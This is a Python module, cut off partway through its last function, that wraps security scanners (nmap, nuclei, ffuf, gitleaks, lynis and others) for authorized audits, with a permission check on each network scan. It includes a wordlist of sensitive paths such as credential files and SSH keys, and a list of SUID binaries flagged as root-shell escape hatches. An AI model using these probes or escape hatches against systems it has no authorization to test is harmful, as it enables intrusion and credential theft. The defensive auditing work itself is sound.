import base64
import csv
import ipaddress
import json
import hashlib
import math
import os
import re
import tempfile
import urllib.error
import urllib.parse
import urllib.request
from collections import Counter
from pathlib import Path
from urllib.parse import urljoin, urlsplit
from xml.etree import ElementTree

from ..external import call
from .domain import UA, _domain
from .machine import SECRETS
from ..tool import (
    ToolError,
    choice,
    directory,
    file,
    folder,
    line,
    number,
    path,
    required,
    table,
    text,
    tool,
)

PERMISSION = ("allowed", "I own this target or have written permission to test it", "no", "yes")
HOST_RX = re.compile(r"^(?=.{1,253}$)[A-Za-z0-9](?:[A-Za-z0-9-]{0,62}[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]{0,62}[A-Za-z0-9])?)*$")
SEVERITY_ORDER = {"critical": 0, "high": 1, "medium": 2, "moderate": 2, "low": 3, "warn": 4, "info": 5, "unknown": 6}

BUILTIN_PATHS = """admin administrator login wp-admin wp-login.php wp-content wp-includes phpmyadmin pma dashboard panel cpanel api api/v1 api/v2
graphql swagger swagger-ui swagger.json openapi.json docs redoc .git .git/HEAD .git/config .env .env.local .env.production .htaccess
.htpasswd .DS_Store .svn .hg config config.php config.json config.yml settings.py web.config backup backups backup.zip backup.tar.gz
db.sql dump.sql database.sql site.zip www.zip old new test tests dev staging tmp temp logs log debug server-status server-info status
health healthz metrics actuator actuator/health actuator/env console shell cgi-bin uploads upload files static assets images media
private secret secrets internal robots.txt sitemap.xml security.txt .well-known/security.txt crossdomain.xml composer.json
composer.lock package.json package-lock.json yarn.lock Gemfile requirements.txt Dockerfile docker-compose.yml .dockerignore
.gitlab-ci.yml .travis.yml Jenkinsfile readme.md README.md CHANGELOG.md LICENSE info.php phpinfo.php test.php index.php index.html
index.bak index.old xmlrpc.php user users account accounts register signup signin auth oauth sso logout portal manager management
jenkins grafana kibana prometheus traefik portainer adminer elmah.axd trace.axd .vscode .idea id_rsa id_rsa.pub .ssh .bash_history
.npmrc .pypirc .aws/credentials""".split()

def _allowed(value: str):
    if value != "yes":
        raise ToolError("Only scan systems you own or have written permission to test. Set the permission field to yes to confirm.")

def _host(value: str, allow_cidr: bool = False) -> str:
    v = required(value, "target").strip()
    if v.startswith("-"):
        raise ToolError("A target cannot start with -")
    if "://" in v:
        v = urlsplit(v).hostname or ""
    v = v.strip("[]").rstrip("/")
    try:
        if "/" in v:
            if not allow_cidr:
                raise ToolError("One host here, not a network range")
            net = ipaddress.ip_network(v, strict=False)
            if net.num_addresses > 256:
                raise ToolError("At most 256 addresses at once (/24)")
            return str(net)
        return str(ipaddress.ip_address(v))
    except ValueError:
        pass
    if not HOST_RX.match(v):
        raise ToolError(f"Not a host name or IP address: {value.strip()}")
    return v.lower()

def _host_port(value: str, default: int) -> tuple[str, int]:
    v = required(value, "target").strip()
    if "://" in v:
        u = urlsplit(v)
        return _host(u.hostname or ""), u.port or (443 if u.scheme == "https" else default)
    m = re.fullmatch(r"\[?([^\]]+?)\]?(?::(\d{1,5}))?", v) if v.count(":") <= 1 or v.startswith("[") else None
    host, port = (m.group(1), m.group(2)) if m else (v, None)
    p = int(port) if port else default
    if not 1 <= p <= 65535:
        raise ToolError("Port must be between 1 and 65535")
    return _host(host), p

def _url(value: str) -> str:
    v = required(value, "URL").strip()
    if v.startswith("-"):
        raise ToolError("A URL cannot start with -")
    if "://" not in v:
        v = "https://" + v
    u = urlsplit(v)
    if u.scheme not in ("http", "https") or not u.hostname:
        raise ToolError("Expected a web address like https://example.com")
    _host(u.hostname)
    return v

def _sev(s: str) -> int:
    return SEVERITY_ORDER.get((s or "unknown").lower(), 6)

@tool("nmap", "sonar", "Port and service scan", "security", "Open ports, services and versions with nmap, read from its XML output",
      line("target", "Host, IP or network (up to /24)"),
      choice("profile", "Profile", "quick: top 100 ports", "standard: top 1000 ports with versions", "all 65535 ports with versions"),
      choice(*PERMISSION), network=True)
def nmap_scan(target, profile, allowed):
    _allowed(allowed)
    t = _host(target, allow_cidr=True)
    args = {"quick": ["-F"], "standard": ["--top-ports", "1000", "-sV"], "all": ["-p-", "-sV"]}[profile.split(":")[0].split()[0]]
    raw = call("nmap", ["-Pn", "-T4", "--open", "-oX", "-", *args, t], timeout=1800)
    try:
        root = ElementTree.fromstring(raw)
    except ElementTree.ParseError:
        raise ToolError("nmap returned no readable result") from None
    rows, hosts = [], 0
    for h in root.iter("host"):
        addr = h.find("address").get("addr") if h.find("address") is not None else "?"
        names = [n.get("name") for n in h.iter("hostname")]
        label = f"{addr} ({names[0]})" if names and names[0] != addr else addr
        ports = [p for p in h.iter("port") if p.find("state") is not None and p.find("state").get("state") == "open"]
        if ports:
            hosts += 1
        for n, p in enumerate(ports):
            s = p.find("service")
            svc = s.get("name", "") if s is not None else ""
            ver = " ".join(x for x in (s.get("product"), s.get("version"), s.get("extrainfo")) if x) if s is not None else ""
            rows.append((label if n == 0 else "", f"{p.get('portid')}/{p.get('protocol')}", svc, ver[:60]))
    stats = root.find("runstats/finished")
    took = f" in {stats.get('elapsed')} s" if stats is not None and stats.get("elapsed") else ""
    if not rows:
        return f"No open ports found on {t}{took} (or the host filters everything)"
    return f"{len(rows)} open ports on {hosts} host{'s' if hosts != 1 else ''}{took}\n\n" + table(rows, ("host", "port", "service", "version"))

@tool("testssl", "temper", "TLS audit", "security", "Protocols, ciphers, certificate and known TLS weaknesses of a server, graded with testssl.sh",
      line("target", "Host or host:port", ""), choice(*PERMISSION), network=True)
def tls_audit(target, allowed):
    _allowed(allowed)
    host, port = _host_port(target, 443)
    with tempfile.TemporaryDirectory() as d:
        out = Path(d) / "r.json"
        call("testssl", ["--quiet", "--color", "0", "--warnings", "off", "--jsonfile", str(out), f"{host}:{port}"], timeout=900,
             ok_codes=tuple(range(250)))
        try:
            items = json.loads(out.read_text())
        except (OSError, json.JSONDecodeError):
            raise ToolError("testssl.sh produced no result: is the port open and speaking TLS?") from None
    by_id = {i.get("id"): i for i in items}
    info = []
    for key, label in (("overall_grade", "grade"), ("cert_commonName", "certificate"), ("cert_notAfter", "valid until"),
                       ("cert_chain_of_trust", "chain of trust"), ("cert_expirationStatus", "expiry")):
        if key in by_id:
            info.append((label, by_id[key].get("finding", "")))
    protos = [i["id"].replace("_", ".") for i in items if re.fullmatch(r"SSLv[23]|TLS1(_[123])?", i.get("id", "")) and "not offered" not in i.get("finding", "")]
    info.append(("protocols offered", ", ".join(protos) or "?"))
    issues = sorted(((i.get("severity", ""), i.get("id", ""), " ".join(i.get("finding", "").split())[:90]) for i in items
                     if i.get("severity", "").upper() in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "WARN")
                     and i.get("id") not in ("engine_problem", "scanProblem")), key=lambda r: _sev(r[0]))
    counts = Counter(r[0] for r in issues)
    out_text = f"{host}:{port}\n\n" + table(info)
    if issues:
        out_text += "\n\n" + ", ".join(f"{n} {s.lower()}" for s, n in sorted(counts.items(), key=lambda kv: _sev(kv[0])))
        out_text += "\n\n" + table(issues, ("severity", "check", "finding"))
    else:
        out_text += "\n\nNo weaknesses reported"
    return out_text

@tool("sslscan", "cipher", "TLS ciphers", "security", "Quick list of protocols and ciphers a server accepts, weak ones marked, with sslscan",
      line("target", "Host or host:port"), choice(*PERMISSION), network=True)
def tls_ciphers(target, allowed):
    _allowed(allowed)
    host, port = _host_port(target, 443)
    raw = call("sslscan", ["--no-colour", "--xml=-", f"{host}:{port}"], timeout=300)
    start = raw.find("<?xml")
    try:
        root = ElementTree.fromstring(raw[start:] if start >= 0 else raw)
    except ElementTree.ParseError:
        raise ToolError("sslscan returned no readable result") from None
    protos = [f"{(p.get('type') or '').upper()}v{p.get('version')}" for p in root.iter("protocol") if p.get("enabled") == "1"]
    rows = []
    for c in root.iter("cipher"):
        strength = c.get("strength", "")
        mark = "weak" if strength in ("null", "anonymous", "weak", "medium") or "RC4" in c.get("cipher", "") or "CBC" in c.get("cipher", "") and c.get("sslversion") in ("TLSv1.0", "SSLv3") else ""
        rows.append((c.get("sslversion"), c.get("cipher"), c.get("bits"), strength, mark))
    hb = [h.get("sslversion") or "?" for h in root.iter("heartbleed") if h.get("vulnerable") == "1"]
    head = table([("target", f"{host}:{port}"), ("protocols", ", ".join(protos) or "none"),
                  ("heartbleed", "VULNERABLE on " + ", ".join(hb) if hb else "not vulnerable")])
    weak = sum(1 for r in rows if r[4])
    return head + f"\n\n{len(rows)} ciphers accepted, {weak} weak\n\n" + table(rows, ("protocol", "cipher", "bits", "strength", ""))

@tool("ssh-audit", "handshake", "SSH audit", "security", "Key exchange, host keys, ciphers and MACs of an SSH server with what to remove, via ssh-audit",
      line("target", "Host or host:port"), choice(*PERMISSION), network=True)
def ssh_audit(target, allowed):
    _allowed(allowed)
    host, port = _host_port(target, 22)
    raw = call("ssh-audit", ["-j", "-p", str(port), host], timeout=120, ok_codes=(0, 1, 2, 3))
    try:
        doc = json.loads(raw)
    except json.JSONDecodeError:
        raise ToolError("ssh-audit returned no readable result: is SSH listening there?") from None
    banner = doc.get("banner", {})
    rows = [("server", f"{banner.get('software') or banner.get('raw', '?')}"), ("target", f"{host}:{port}")]
    rec = doc.get("recommendations", {})
    issues = []
    for level in ("critical", "warning"):
        for action, groups in rec.get(level, {}).items():
            for kind, items in groups.items():
                for it in items:
                    issues.append((level, action, kind, it.get("name", "")))
    cves = [(c.get("name"), c.get("cvssv2"), c.get("description", "")[:70]) for c in doc.get("cves", [])]
    out = table(rows)
    out += "\n\n" + (table(issues, ("level", "action", "kind", "algorithm")) if issues else "Nothing to change: the configuration is clean")
    if cves:
        out += "\n\nKnown vulnerabilities of this version\n" + table(cves, ("CVE", "CVSS", "description"))
    return out

@tool("nuclei", "sweep", "Vulnerability templates", "security",
      "Known vulnerabilities, exposures and misconfigurations of a website with nuclei templates (no DoS, fuzzing or brute force)",
      line("url", "Website"), choice("severity", "Report", "medium and up", "low and up", "everything incl. info"),
      choice("depth", "Depth", "fast: templates for the detected technology", "full: every template (slow, 10+ min)"), choice(*PERMISSION),
      network=True)
def nuclei_scan(url, severity, depth, allowed):
    _allowed(allowed)
    u = _url(url)
    sev = {"medium": "medium,high,critical", "low": "low,medium,high,critical", "everything": "info,low,medium,high,critical"}[severity.split()[0]]
    templates = [p for p in (Path.home() / "nuclei-templates", Path.home() / ".local/share/nuclei/nuclei-templates",
                             Path("/usr/share/nuclei-templates")) if (p / "http").is_dir()]
    args = ["-u", u, "-jsonl", "-silent", "-nc", "-duc", "-severity", sev, "-rl", "50", "-timeout", "10",
            "-etags", "dos,fuzz,intrusive,bruteforce,default-login,osint"]
    if templates:
        t = templates[0]
        if depth.startswith("fast"):
            for sub in ("exposures", "misconfiguration", "technologies", "exposed-panels", "vulnerabilities/generic"):
                args += ["-t", str(t / "http" / sub)]
        else:
            args += ["-t", str(t)]
            for sub in ("default-logins", "credential-stuffing", "token-spray", "fuzzing", "osint"):
                args += ["-et", str(t / "http" / sub)]
    try:
        raw = call("nuclei", args, timeout=1800)
    except ToolError as e:
        if "no templates" in str(e):
            raise ToolError("nuclei has no templates yet: run `nuclei -update-templates` once (downloads them to ~/nuclei-templates)") from None
        raise
    rows = []
    for ln in raw.splitlines():
        try:
            r = json.loads(ln)
        except json.JSONDecodeError:
            continue
        info = r.get("info", {})
        name = info.get("name", "") + (f": {r['matcher-name']}" if r.get("matcher-name") else "")
        extra = ", ".join(r.get("extracted-results") or [])[:40]
        rows.append((info.get("severity", "?"), r.get("template-id", "?"), (name + (f" ({extra})" if extra else ""))[:70], r.get("matched-at", "")[:60]))
    if not rows:
        return f"No findings at {sev.split(',')[0]} or above for {u}"
    rows.sort(key=lambda r: _sev(r[0]))
    counts = Counter(r[0] for r in rows)
    return (", ".join(f"{n} {s}" for s, n in sorted(counts.items(), key=lambda kv: _sev(kv[0]))) + "\n\n"
            + table(rows, ("severity", "template", "name", "where")))

@tool("nikto", "probe", "Web server check", "security", "Outdated server software, risky files and missing hardening on a web server, with nikto (DoS tests off)",
      line("url", "Website"), choice(*PERMISSION), network=True)
def nikto_scan(url, allowed):
    _allowed(allowed)
    u = _url(url)
    with tempfile.TemporaryDirectory() as d:
        out = Path(d) / "n.json"
        call("nikto", ["-h", u, "-Format", "json", "-o", str(out), "-Tuning", "x6", "-maxtime", "900s", "-ask", "no", "-nointeractive"],
             timeout=1000, ok_codes=(0, 1))
        try:
            doc = json.loads(out.read_text())
        except (OSError, json.JSONDecodeError):
            raise ToolError("nikto produced no result: is the site reachable?") from None
    hosts = doc if isinstance(doc, list) else [doc]
    rows, head = [], []
    for h in hosts:
        head.append((h.get("host", "?"), h.get("ip", ""), h.get("port", ""), h.get("banner", "")))
        for v in h.get("vulnerabilities", []):
            rows.append((v.get("method", ""), v.get("url", "")[:50], v.get("msg", "")[:100]))
    out_text = table(head, ("host", "ip", "port", "server"))
    return out_text + (f"\n\n{len(rows)} findings\n\n" + table(rows, ("method", "path", "finding")) if rows else "\n\nNo findings")

@tool("ffuf", "tunnel", "Hidden paths", "security", "Forgotten files and folders on your website (backups, .git, admin panels) with ffuf",
      line("url", "Website"), choice("wordlist", "Word list", "built-in (150 common paths)", "SecLists common.txt", "SecLists raft-medium-directories"),
      line("extensions", "Also try extensions (e.g. .php,.bak)", ""), choice(*PERMISSION), network=True)
def ffuf_scan(url, wordlist, extensions, allowed):
    _allowed(allowed)
    base = _url(url).rstrip("/")
    ext = [e.strip() if e.strip().startswith(".") else "." + e.strip() for e in extensions.split(",") if e.strip()]
    if any(not re.fullmatch(r"\.[A-Za-z0-9]{1,8}", e) for e in ext):
        raise ToolError("Extensions look like .php,.bak")
    with tempfile.TemporaryDirectory() as d:
        if wordlist.startswith("built-in"):
            wl = Path(d) / "words.txt"
            wl.write_text("\n".join(BUILTIN_PATHS))
        else:
            name = "common.txt" if "common" in wordlist else "raft-medium-directories.txt"
            cands = [Path(p) / "Discovery/Web-Content" / name for p in ("/usr/share/seclists", "/usr/share/wordlists/seclists", "/opt/seclists")]
            wl = next((c for c in cands if c.is_file()), None)
            if not wl:
                raise ToolError("SecLists is not installed (pacman -S seclists / apt install seclists): use the built-in list")
        out = Path(d) / "r.json"
        args = ["-u", f"{base}/FUZZ", "-w", str(wl), "-of", "json", "-o", str(out), "-s", "-ac", "-rate", "50", "-t", "20",
                "-timeout", "10", "-mc", "200,204,301,302,307,308,401,403,405"]
        if ext:
            args += ["-e", ",".join(ext)]
        call("ffuf", args, timeout=1800)
        try:
            doc = json.loads(out.read_text())
        except (OSError, json.JSONDecodeError):
            raise ToolError("ffuf produced no result: is the site reachable?") from None
    rows = sorted(((r.get("status"), "/" + r.get("input", {}).get("FUZZ", ""), r.get("length"), r.get("redirectlocation", "")[:50])
                   for r in doc.get("results", [])), key=lambda r: (r[0], r[1]))
    if not rows:
        return f"Nothing found beyond the normal pages of {base}"
    risky = [r[1] for r in rows if re.search(r"\.git|\.env|backup|dump|\.sql|\.zip|\.tar|id_rsa|\.ssh|credentials|phpinfo|server-status|actuator", r[1])]
    out_text = f"{len(rows)} paths answer on {base}\n\n" + table(rows, ("status", "path", "bytes", "redirect"))
    if risky:
        out_text += "\n\n! should not be public: " + ", ".join(risky)
    return out_text

@tool("whatweb", "badge", "Web technologies", "security", "Server, framework, CMS, libraries and their versions behind a website, with whatweb",
      line("url", "Website"), choice(*PERMISSION), network=True)
def whatweb_scan(url, allowed):
    _allowed(allowed)
    u = _url(url)
    with tempfile.TemporaryDirectory() as d:
        out = Path(d) / "w.json"
        call("whatweb", ["--color=never", "-q", "-a", "1", f"--log-json={out}", u], timeout=180)
        try:
            doc = json.loads(out.read_text() or "[]")
        except (OSError, json.JSONDecodeError):
            raise ToolError("whatweb produced no result") from None
    rows = []
    for page in doc:
        for name, data in sorted(page.get("plugins", {}).items()):
            detail = ", ".join(str(x) for x in (data.get("version") or data.get("string") or data.get("os") or [])[:3])
            rows.append((page.get("http_status", ""), page.get("target", "")[:40], name, detail[:70]))
    if not rows:
        raise ToolError("whatweb recognised nothing")
    return table(rows, ("status", "page", "technology", "details"))

@tool("wafw00f", "shield", "Firewall detection", "security", "Whether a website sits behind a web application firewall or CDN, and which one",
      line("url", "Website"), choice(*PERMISSION), network=True)
def waf_detect(url, allowed):
    _allowed(allowed)
    u = _url(url)
    with tempfile.TemporaryDirectory() as d:
        out = Path(d) / "w.json"
        call("wafw00f", ["-f", "json", "-o", str(out), u], timeout=180)
        try:
            doc = json.loads(out.read_text() or "[]")
        except (OSError, json.JSONDecodeError):
            raise ToolError("wafw00f produced no result") from None
    rows = [(r.get("url"), "yes" if r.get("detected") else "no", r.get("firewall") or "-", r.get("manufacturer") or "-") for r in doc]
    if not rows:
        raise ToolError("wafw00f produced no result")
    return table(rows, ("site", "firewall", "product", "maker"))

@tool("trivy", "triage", "Vulnerable dependencies", "security",
      "Known CVEs in a project's dependencies, plus leaked secrets and risky Dockerfile or Terraform settings, with trivy",
      folder("folder", "Project folder", "."), choice("scan", "Look for", "vulnerabilities", "vulnerabilities, secrets and misconfigurations"))
def trivy_scan(folder, scan):
    root = directory(folder)
    scanners = "vuln" if scan == "vulnerabilities" else "vuln,secret,misconfig"
    raw = call("trivy", ["fs", "--quiet", "--format", "json", "--scanners", scanners, str(root)], timeout=1800)
    try:
        doc = json.loads(raw)
    except json.JSONDecodeError:
        raise ToolError("trivy returned no readable result") from None
    if not doc.get("Results"):
        return (f"Nothing trivy can check in {root}: it needs lock files or pinned versions "
                "(package-lock.json, yarn.lock, uv.lock, poetry.lock, requirements.txt with ==, Cargo.lock, go.sum, Gemfile.lock...)")
    vulns, secrets, misconf = [], [], []
    for res in doc.get("Results") or []:
        target = res.get("Target", "")
        for v in res.get("Vulnerabilities") or []:
            vulns.append((v.get("Severity", "?"), v.get("PkgName", ""), v.get("InstalledVersion", ""), v.get("FixedVersion") or "no fix yet",
                          v.get("VulnerabilityID", ""), (v.get("Title") or "")[:50]))
        for s in res.get("Secrets") or []:
            secrets.append((s.get("Severity", "?"), f"{target}:{s.get('StartLine', '?')}", s.get("Title", "")))
        for m in res.get("Misconfigurations") or []:
            if m.get("Status") == "FAIL":
                misconf.append((m.get("Severity", "?"), target, m.get("ID", ""), (m.get("Title") or "")[:60]))
    parts = []
    if vulns:
        vulns.sort(key=lambda r: _sev(r[0]))
        c = Counter(r[0] for r in vulns)
        parts.append(f"{len(vulns)} vulnerable packages: " + ", ".join(f"{n} {s.lower()}" for s, n in sorted(c.items(), key=lambda kv: _sev(kv[0])))
                     + "\n\n" + table(vulns[:300], ("severity", "package", "installed", "fixed in", "id", "title")))
    if secrets:
        parts.append(f"{len(secrets)} secrets\n\n" + table(secrets, ("severity", "where", "kind")))
    if misconf:
        parts.append(f"{len(misconf)} misconfigurations\n\n" + table(sorted(misconf, key=lambda r: _sev(r[0])), ("severity", "file", "id", "problem")))
    return "\n\n".join(parts) if parts else f"Nothing found in {root} (no known vulnerable dependencies{'' if scanners == 'vuln' else ', secrets or misconfigurations'})"

@tool("gitleaks", "informant", "Secrets in git history", "security",
      "Passwords, keys and tokens ever committed to a repository, even if deleted since, with gitleaks (values redacted)",
      folder("folder", "Repository or folder", "."), choice("mode", "Search", "whole git history", "current files only"))
def gitleaks_scan(folder, mode):
    root = directory(folder)
    with tempfile.TemporaryDirectory() as d:
        out = Path(d) / "g.json"
        sub = ["git", str(root)] if mode.startswith("whole") else ["dir", str(root)]
        if sub[0] == "git" and not (root / ".git").exists():
            raise ToolError(f"{root} is not a git repository: choose current files only")
        call("gitleaks", [*sub, "--no-banner", "--redact", "--report-format", "json", "--report-path", str(out), "--exit-code", "0"], timeout=900)
        try:
            items = json.loads(out.read_text() or "[]")
        except (OSError, json.JSONDecodeError):
            raise ToolError("gitleaks produced no result") from None
    if not items:
        return f"No secrets found in {root}"
    rows = [(i.get("RuleID", ""), f"{i.get('File', '')}:{i.get('StartLine', '')}", (i.get("Commit") or "")[:8] or "-", (i.get("Date") or "")[:10])
            for i in items]
    kinds = Counter(r[0] for r in rows)
    return (f"{len(rows)} secrets: " + ", ".join(f"{n} {k}" for k, n in kinds.most_common()) + "\n\n" + table(rows, ("kind", "where", "commit", "date"))
            + "\n\nA secret in git history stays readable after deletion: revoke and replace it, then rewrite history if the repo is public.")

@tool("lynis", "inspection", "Hardening audit", "security", "How well this Linux machine is hardened: warnings, suggestions and a score, with Lynis")
def lynis_audit():
    with tempfile.TemporaryDirectory() as d:
        report, log = Path(d) / "r.dat", Path(d) / "l.log"
        call("lynis", ["audit", "system", "--quick", "--no-colors", "--report-file", str(report), "--logfile", str(log)], timeout=900)
        try:
            lines = report.read_text(errors="replace").splitlines()
        except OSError:
            raise ToolError("Lynis wrote no report") from None
    data, warnings, suggestions = {}, [], []
    for ln in lines:
        k, _, v = ln.partition("=")
        if k == "warning[]":
            warnings.append(v.split("|")[:2])
        elif k == "suggestion[]":
            suggestions.append(v.split("|")[:2])
        else:
            data[k] = v
    head = table([("hardening index", f"{data.get('hardening_index', '?')} / 100"), ("tests run", data.get("lynis_tests_done", "?")),
                  ("system", f"{data.get('os_name', '')} {data.get('os_version', '')}".strip()),
                  ("privileged", "yes" if getattr(os, "geteuid", lambda: 1)() == 0 else "no: some tests need root")])
    out = head
    if warnings:
        out += f"\n\n{len(warnings)} warnings\n" + table([(w[0], w[1][:100]) for w in warnings])
    if suggestions:
        out += f"\n\n{len(suggestions)} suggestions\n" + table([(s[0], s[1][:100]) for s in suggestions[:60]])
    return out

@tool("yara", "omen", "YARA scan", "security", "Match files against YARA rules, e.g. malware signatures you downloaded or wrote",
      path("rules", "Rules file (.yar)"), path("target", "File or folder to scan"))
def yara_scan(rules, target):
    r = file(rules)
    t = Path(required(target, "target")).expanduser()
    if not t.exists():
        raise ToolError(f"No such file or folder: {t}")
    raw = call("yara", ["-r", "-w", "-N", str(r), str(t)], timeout=900)
    hits = [ln.split(" ", 1) for ln in raw.splitlines() if " " in ln]
    if not hits:
        return f"No rule matched in {t}"
    by_rule = Counter(h[0] for h in hits)
    return (f"{len(hits)} matches\n\n" + table(by_rule.most_common(), ("rule", "files")) + "\n\n"
            + table([(h[0], h[1]) for h in hits[:300]], ("rule", "file")))

@tool("checksec", "armor", "Binary hardening", "security", "Which exploit mitigations a program was built with: RELRO, canary, NX, PIE, FORTIFY, CFI",
      path("path", "Program or library"))
def checksec_file(path):
    p = file(path)
    raw = call("checksec", ["file", str(p), "-o", "json", "--no-banner"], timeout=60)
    try:
        doc = json.loads(raw[raw.find("["):] if "[" in raw else raw)
    except json.JSONDecodeError:
        raise ToolError("checksec returned no readable result: is it an ELF binary?") from None
    entry = doc[0] if isinstance(doc, list) and doc else doc
    checks = entry.get("checks", {}) if isinstance(entry, dict) else {}
    if not checks:
        raise ToolError("checksec found nothing to check: is it an ELF binary?")
    mark = {"green": "good", "red": "MISSING", "yellow": "partial", "unset": ""}
    rows = [(k.replace("_", " "), v.get("value", ""), mark.get(v.get("status", ""), v.get("status", ""))) for k, v in checks.items()]
    bad = [r[0] for r in rows if r[2] == "MISSING"]
    return table(rows, ("check", "value", "")) + (f"\n\nMissing: {', '.join(bad)}" if bad else "")

SYSCTL = [
    ("kernel.kptr_restrict", ">=1", "hides kernel addresses from users"),
    ("kernel.dmesg_restrict", "=1", "kernel log only for root"),
    ("kernel.randomize_va_space", "=2", "full address space randomization"),
    ("kernel.yama.ptrace_scope", ">=1", "processes cannot debug unrelated processes"),
    ("kernel.unprivileged_bpf_disabled", ">=1", "no BPF programs for normal users"),
    ("net.core.bpf_jit_harden", "=2", "hardened BPF JIT"),
    ("kernel.perf_event_paranoid", ">=2", "limits perf profiling for users"),
    ("dev.tty.ldisc_autoload", "=0", "no autoloading of TTY line disciplines"),
    ("vm.unprivileged_userfaultfd", "=0", "userfaultfd only for root"),
    ("fs.protected_hardlinks", "=1", "hardlink tricks in shared folders blocked"),
    ("fs.protected_symlinks", "=1", "symlink tricks in shared folders blocked"),
    ("fs.protected_fifos", ">=1", "FIFO tricks in shared folders blocked"),
    ("fs.protected_regular", ">=1", "file tricks in shared folders blocked"),
    ("fs.suid_dumpable", "=0", "no core dumps of setuid programs"),
    ("net.ipv4.tcp_syncookies", "=1", "SYN flood protection"),
    ("net.ipv4.conf.all.rp_filter", ">=1", "spoofed source addresses dropped"),
    ("net.ipv4.conf.all.accept_redirects", "=0", "ICMP redirects ignored"),
    ("net.ipv6.conf.all.accept_redirects", "=0", "IPv6 ICMP redirects ignored"),
    ("net.ipv4.conf.all.send_redirects", "=0", "this machine does not send redirects"),
    ("net.ipv4.conf.all.accept_source_route", "=0", "source routed packets dropped"),
    ("net.ipv4.icmp_echo_ignore_broadcasts", "=1", "no smurf amplification"),
    ("net.ipv4.conf.all.log_martians", "=1", "impossible packets are logged"),
]

def _sysctl_ok(value: str, rule: str) -> bool:
    try:
        v = int(value.split()[0])
    except (ValueError, IndexError):
        return False
    op, want = rule[:2] if rule.startswith(">=") else rule[:1], int(rule.lstrip(">="))
    return v >= want if op == ">=" else v == want

@tool("sysctl", "bulwark", "Kernel hardening", "security", "Kernel and network settings (sysctl), lockdown and Secure Boot of this Linux machine, with the lines to fix them")
def kernel_hardening():
    from pathlib import Path as P

    base = P("/proc/sys")
    if not base.is_dir():
        raise ToolError("This check needs Linux (/proc/sys)")
    rows, fixes, good, checked = [], [], 0, 0
    for key, rule, what in SYSCTL:
        f = base / key.replace(".", "/")
        try:
            val = f.read_text().strip()
        except PermissionError:
            rows.append((key, "?", rule.lstrip("="), "needs root", what))
            continue
        except OSError:
            rows.append((key, "-", rule.lstrip("="), "not in this kernel", what))
            continue
        checked += 1
        ok = _sysctl_ok(val, rule)
        good += ok
        if not ok:
            fixes.append(f"{key} = {rule.lstrip('>=')}")
        rows.append((key, val, rule.lstrip("="), "ok" if ok else "WEAK", what))
    lock = P("/sys/kernel/security/lockdown")
    lockdown = re.search(r"\[(\w+)\]", lock.read_text()).group(1) if lock.is_file() else "unknown"
    sb = next(P("/sys/firmware/efi/efivars").glob("SecureBoot-*"), None) if P("/sys/firmware/efi/efivars").is_dir() else None
    secure = "on" if sb and sb.read_bytes()[-1:] == b"\x01" else "off" if sb else "no EFI"
    head = table([("score", f"{good} of {checked} readable settings hardened"), ("kernel lockdown", lockdown), ("Secure Boot", secure)])
    out = head + "\n\n" + table(rows, ("setting", "now", "want", "", "why"))
    if fixes:
        out += "\n\nTo fix, put these in /etc/sysctl.d/90-hardening.conf and run sudo sysctl --system (test first: some break debuggers or containers):\n"
        out += "\n".join(fixes)
    return out

NORMAL_SUID = {"sudo", "su", "passwd", "chsh", "chfn", "newgrp", "gpasswd", "mount", "umount", "pkexec", "fusermount", "fusermount3", "ping",
               "unix_chkpwd", "polkit-agent-helper-1", "dbus-daemon-launch-helper", "ssh-keysign", "Xorg.wrap", "chage", "expiry", "crontab",
               "at", "sg", "newuidmap", "newgidmap", "mount.cifs", "mount.nfs", "ntfs-3g", "userhelper", "snap-confine", "chrome-sandbox",
               "firejail", "bwrap", "sudoedit", "wall", "write", "locate", "plocate", "ssh-agent", "utempter", "mount.ecryptfs_private",
               "Xorg", "suexec", "vmware-user-suid-wrapper", "kismet_cap_linux_wifi", "dumpcap", "doas", "run0", "unix2_chkpwd",
               "pam_timestamp_check", "staprun", "VBoxHeadless", "VBoxNetAdpCtl", "VBoxNetDHCP", "VBoxNetNAT", "VBoxSDL", "VBoxVolInfo",
               "VirtualBoxVM", "nvidia-modprobe", "mullvad-exclude", "qemu-bridge-helper", "libgtop_server2", "mail-dotlock", "traceroute", "mtr-packet", "gamemoded", "procmail", "screen", "cardctl", "ksu", "lockdev", "postdrop",
               "postqueue", "maildrop", "Xvnc", "vncserver", "spice-client-glib-usb-acl-helper", "fping", "arping", "chromium-sandbox"}
GTFO = {"bash", "sh", "dash", "zsh", "fish", "ksh", "find", "vim", "vi", "nvim", "nano", "less", "more", "python", "python3", "perl", "ruby",
        "lua", "awk", "gawk", "nmap", "env", "cp", "mv", "tar", "zip", "docker", "node", "php", "tee", "dd", "chmod", "chown", "nice",
        "taskset", "strace", "gdb", "openssl", "wget", "curl", "rsync", "systemctl", "busybox", "ed", "sed", "socat", "nc", "ncat", "git",
        "make", "xargs", "timeout", "stdbuf", "ionice", "flock", "install", "base64", "xxd", "cat", "head", "tail", "rlwrap", "expect"}

@tool("suid", "elevator", "SUID audit", "security", "Programs that run with root or group rights (SUID/SGID): unusual ones and known escape hatches flagged",
      folder("folder", "Where to look", "/usr"))
def suid_audit(folder):
    import os
    import stat as st

    root = directory(folder)
    if os.name == "nt":
        raise ToolError("SUID bits exist on Linux and macOS, not on Windows")
    rows, flagged, seen = [], 0, 0
    for base, dirs, names in os.walk(root, onerror=lambda e: None):
        dirs[:] = [d for d in dirs if not os.path.islink(os.path.join(base, d)) and os.path.join(base, d) not in ("/proc", "/sys", "/dev", "/run")]
        for n in names:
            full = os.path.join(base, n)
            try:
                s = os.lstat(full)
            except OSError:
                continue
            seen += 1
            if not st.S_ISREG(s.st_mode) or not s.st_mode & (st.S_ISUID | st.S_ISGID):
                continue
            kind = "+".join(k for k, bit in (("SUID", st.S_ISUID), ("SGID", st.S_ISGID)) if s.st_mode & bit)
            name = re.sub(r"[\d.]+$", "", n) or n
            notes = []
            if name in GTFO or n in GTFO:
                notes.append("ESCAPE HATCH: gives a root shell (GTFOBins)")
            elif n not in NORMAL_SUID and name not in NORMAL_SUID:
                notes.append("unusual")
            if s.st_mode & st.S_IWOTH:
                notes.append("WORLD-WRITABLE")
            if s.st_uid != 0 and s.st_mode & st.S_ISUID:
                notes.append(f"owned by uid {s.st_uid}")
            flagged += bool(notes)
            rows.append((kind, f"{st.filemode(s.st_mode)}", full, ", ".join(notes)))
            if seen > 2_000_000:
                break
    if not rows:
        return f"No SUID or SGID programs under {root}"
    rows.sort(key=lambda r: (not r[3], r[2]))
